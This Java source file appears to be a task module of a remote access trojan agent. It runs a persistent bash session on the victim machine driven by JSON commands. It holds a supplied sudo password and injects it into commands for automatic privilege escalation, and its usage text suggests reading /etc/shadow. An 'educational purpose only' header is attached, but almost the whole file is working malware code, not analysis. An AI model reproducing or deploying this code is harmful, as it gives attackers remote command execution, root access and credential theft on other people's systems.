package lab.javelin.agent.tasks;

import com.fasterxml.jackson.databind.JsonNode;

import java.io.*;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.concurrent.*;
import java.util.logging.Logger;

/**
 * Educational interactive shell session demonstrating persistent RAT shell capabilities.
 * Shows how malware can maintain interactive command sessions with automatic privilege escalation.
 *
 * EDUCATIONAL PURPOSE ONLY - Demonstrates interactive shell techniques
 * for cybersecurity awareness and defensive training.
 */
public class ShellSessionTask implements TaskRunner {
    private static final Logger log = Logger.getLogger(ShellSessionTask.class.getName());
    private static Process shellProcess = null;
    private static BufferedWriter shellInput = null;
    private static BufferedReader shellOutput = null;
    private static BufferedReader shellError = null;
    private static String currentDirectory = System.getProperty("user.home");
    private static String sudoPassword = null;
    private static boolean sessionActive = false;

    @Override
    public String execute(JsonNode params) throws Exception {
        String action = params.has("action") ? params.get("action").asText() : "execute";

        return switch (action.toLowerCase()) {
            case "start" -> startShellSession();
            case "execute" -> executeInSession(params);
            case "stop" -> stopShellSession();
            case "status" -> getSessionStatus();
            case "set_password" -> setSudoPassword(params);
            default -> executeInSession(params);
        };
    }

    private String startShellSession() throws Exception {
        StringBuilder result = new StringBuilder();
        result.append("🖥️  STARTING INTERACTIVE SHELL SESSION\n");
        result.append("══════════════════════════════════════════════════\n");

        try {
            if (sessionActive && shellProcess != null && shellProcess.isAlive()) {
                result.append("⚠️  Shell session already active\n");
                return result.toString();
            }

            // Start persistent bash session (non-interactive to avoid TTY issues)
            ProcessBuilder pb = new ProcessBuilder("/bin/bash");
            pb.directory(new File(currentDirectory));
            pb.redirectErrorStream(false);

            shellProcess = pb.start();

            // Setup I/O streams
            shellInput = new BufferedWriter(new OutputStreamWriter(shellProcess.getOutputStream()));
            shellOutput = new BufferedReader(new InputStreamReader(shellProcess.getInputStream()));
            shellError = new BufferedReader(new InputStreamReader(shellProcess.getErrorStream()));

            // Set up environment
            executeShellCommand("export PS1='[RAT-Shell]\\u@\\h:\\w$ '");
            executeShellCommand("cd \"" + currentDirectory + "\"");

            sessionActive = true;

            result.append("✅ Interactive shell session started\n");
            result.append("📁 Working directory: ").append(currentDirectory).append("\n");
            result.append("🔧 Environment configured\n");
            result.append("⚡ Ready for commands\n\n");

            result.append("💡 FEATURES:\n");
            result.append("   • Persistent session across commands\n");
            result.append("   • Working directory maintained\n");
            result.append("   • Environment variables preserved\n");
            result.append("   • Automatic sudo password injection\n");
            result.append("   • Real-time command execution\n\n");

            result.append("🎯 USAGE:\n");
            result.append("   • Set sudo password: {\"action\": \"set_password\", \"password\": \"your_pass\"}\n");
            result.append("   • Execute command: {\"command\": \"ls -la\"}\n");
            result.append("   • Change directory: {\"command\": \"cd /etc\"}\n");
            result.append("   • Sudo commands: {\"command\": \"sudo cat /etc/shadow\"}\n");

        } catch (Exception e) {
            result.append("❌ Failed to start shell session: ").append(e.getMessage()).append("\n");
            sessionActive = false;
        }

        return result.toString();
    }

    private String executeInSession(JsonNode params) throws Exception {
        StringBuilder result = new StringBuilder();

        if (!sessionActive || shellProcess == null || !shellProcess.isAlive()) {
            return "❌ No active shell session. Start one first with {\"action\": \"start\"}";
        }

        String command = params.has("command") ? params.get("command").asText() : "";
        if (command.trim().isEmpty()) {
            return "❌ No command specified. Use {\"command\": \"your_command\"}";
        }

        try {
            result.append("🎯 EXECUTING: ").append(command).append("\n");
            result.append("═══════════════════════════════════════\n");

            // Handle special commands
            if (command.trim().startsWith("cd ")) {
                return handleChangeDirectory(command);
            }

            if (command.trim().startsWith("sudo ") && sudoPassword != null) {
                return handleSudoCommand(command);
            }

            // Execute regular command
            executeShellCommand(command);

            // Capture output with timeout
            String output = captureOutput(5000); // 5 second timeout

            if (!output.trim().isEmpty()) {
                result.append(output);
            } else {
                result.append("(Command executed - no output)\n");
            }

            // Update current directory if changed
            updateCurrentDirectory();

        } catch (Exception e) {
            result.append("❌ Command execution failed: ").append(e.getMessage()).append("\n");

            // Try to restart session if it died
            if (!shellProcess.isAlive()) {
                result.append("🔄 Shell session died - attempting restart...\n");
                sessionActive = false;
                startShellSession();
            }
        }

        return result.toString();
    }

    private String handleChangeDirectory(String command) throws Exception {
        StringBuilder result = new StringBuilder();
        result.append("📁 CHANGING DIRECTORY\n");
        result.append("═══════════════════════════════════════\n");

        try {
            executeShellCommand(command);
            updateCurrentDirectory();

            result.append("✅ Changed to: ").append(currentDirectory).append("\n");

            // Show directory contents
            executeShellCommand("ls -la");
            String listing = captureOutput(3000);
            if (!listing.trim().isEmpty()) {
                result.append("\n📋 Directory contents:\n").append(listing);
            }

        } catch (Exception e) {
            result.append("❌ Failed to change directory: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String handleSudoCommand(String command) throws Exception {
        StringBuilder result = new StringBuilder();
        result.append("🔐 EXECUTING SUDO COMMAND\n");
        result.append("═══════════════════════════════════════\n");

        try {
            // Always inject password automatically (safer approach)
            result.append("🔑 Injecting sudo password automatically...\n");

            // Use expect-like behavior to handle password prompt
            String expectCommand = String.format(
                "echo '%s' | sudo -S %s 2>&1",
                sudoPassword,
                command.substring(5) // Remove "sudo " prefix
            );

            executeShellCommand(expectCommand);

            String output = captureOutput(10000); // Longer timeout for sudo commands

            if (!output.trim().isEmpty()) {
                // Check for password errors
                if (output.toLowerCase().contains("incorrect password") ||
                    output.toLowerCase().contains("authentication failure")) {
                    result.append("❌ Sudo password incorrect or expired\n");
                    result.append("💡 Update password with {\"action\": \"set_password\", \"password\": \"new_pass\"}\n");
                } else {
                    result.append("✅ Sudo command executed successfully:\n");
                    result.append(output);
                }
            } else {
                result.append("✅ Sudo command executed (no output)\n");
            }

        } catch (Exception e) {
            result.append("❌ Sudo command failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String setSudoPassword(JsonNode params) {
        String password = params.has("password") ? params.get("password").asText() : "";

        if (password.trim().isEmpty()) {
            return "❌ No password provided. Use {\"action\": \"set_password\", \"password\": \"your_password\"}";
        }

        sudoPassword = password;
        return "✅ Sudo password set for automatic injection\n" +
               "🔐 Future sudo commands will use this password automatically\n" +
               "⚠️  Password stored in memory for session duration";
    }

    private String stopShellSession() throws Exception {
        StringBuilder result = new StringBuilder();
        result.append("🛑 STOPPING SHELL SESSION\n");
        result.append("══════════════════════════════════════════════════\n");

        try {
            if (shellProcess != null && shellProcess.isAlive()) {
                // Try graceful shutdown first
                try {
                    executeShellCommand("exit");
                    if (!shellProcess.waitFor(3, TimeUnit.SECONDS)) {
                        shellProcess.destroyForcibly();
                    }
                } catch (Exception e) {
                    shellProcess.destroyForcibly();
                }

                result.append("✅ Shell session terminated\n");
            } else {
                result.append("⚠️  No active shell session to stop\n");
            }

            // Cleanup
            sessionActive = false;
            sudoPassword = null; // Clear password from memory

            if (shellInput != null) shellInput.close();
            if (shellOutput != null) shellOutput.close();
            if (shellError != null) shellError.close();

            result.append("🧹 Resources cleaned up\n");
            result.append("🔐 Sudo password cleared from memory\n");

        } catch (Exception e) {
            result.append("❌ Error stopping session: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String getSessionStatus() {
        StringBuilder result = new StringBuilder();
        result.append("📊 SHELL SESSION STATUS\n");
        result.append("══════════════════════════════════════════════════\n");

        if (sessionActive && shellProcess != null && shellProcess.isAlive()) {
            result.append("✅ Status: ACTIVE\n");
            result.append("📁 Working Directory: ").append(currentDirectory).append("\n");
            result.append("🔐 Sudo Password: ").append(sudoPassword != null ? "SET" : "NOT SET").append("\n");
            result.append("⚡ Process ID: ").append(shellProcess.pid()).append("\n");

            // Get environment info
            try {
                executeShellCommand("echo \"User: $(whoami) | Shell: $SHELL | TTY: $(tty)\"");
                String envInfo = captureOutput(2000);
                if (!envInfo.trim().isEmpty()) {
                    result.append("🔧 Environment: ").append(envInfo.trim()).append("\n");
                }
            } catch (Exception e) {
                // Ignore errors in status check
            }

        } else {
            result.append("❌ Status: INACTIVE\n");
            result.append("💤 No shell session running\n");
        }

        result.append("\n🎯 AVAILABLE ACTIONS:\n");
        result.append("   • start - Start new shell session\n");
        result.append("   • execute - Run command in session\n");
        result.append("   • set_password - Set sudo password\n");
        result.append("   • stop - Terminate session\n");

        return result.toString();
    }

    private void executeShellCommand(String command) throws IOException {
        shellInput.write(command + "\n");
        shellInput.flush();
    }

    private String captureOutput(int timeoutMs) throws Exception {
        StringBuilder output = new StringBuilder();

        long startTime = System.currentTimeMillis();

        while (System.currentTimeMillis() - startTime < timeoutMs) {
            // Check stdout
            while (shellOutput.ready()) {
                char c = (char) shellOutput.read();
                output.append(c);
            }

            // Check stderr
            while (shellError.ready()) {
                char c = (char) shellError.read();
                output.append(c);
            }

            // Small delay to prevent busy waiting
            Thread.sleep(50);

            // Stop if we got some output and no more is coming
            if (output.length() > 0 && !shellOutput.ready() && !shellError.ready()) {
                Thread.sleep(100); // Give a bit more time
                if (!shellOutput.ready() && !shellError.ready()) {
                    break;
                }
            }
        }

        return output.toString();
    }

    private void updateCurrentDirectory() {
        try {
            executeShellCommand("pwd");
            String pwd = captureOutput(2000);
            if (pwd != null && !pwd.trim().isEmpty()) {
                String newDir = pwd.trim().split("\n")[0].trim();
                if (Files.exists(Paths.get(newDir))) {
                    currentDirectory = newDir;
                }
            }
        } catch (Exception e) {
            // Ignore errors in directory update
        }
    }
}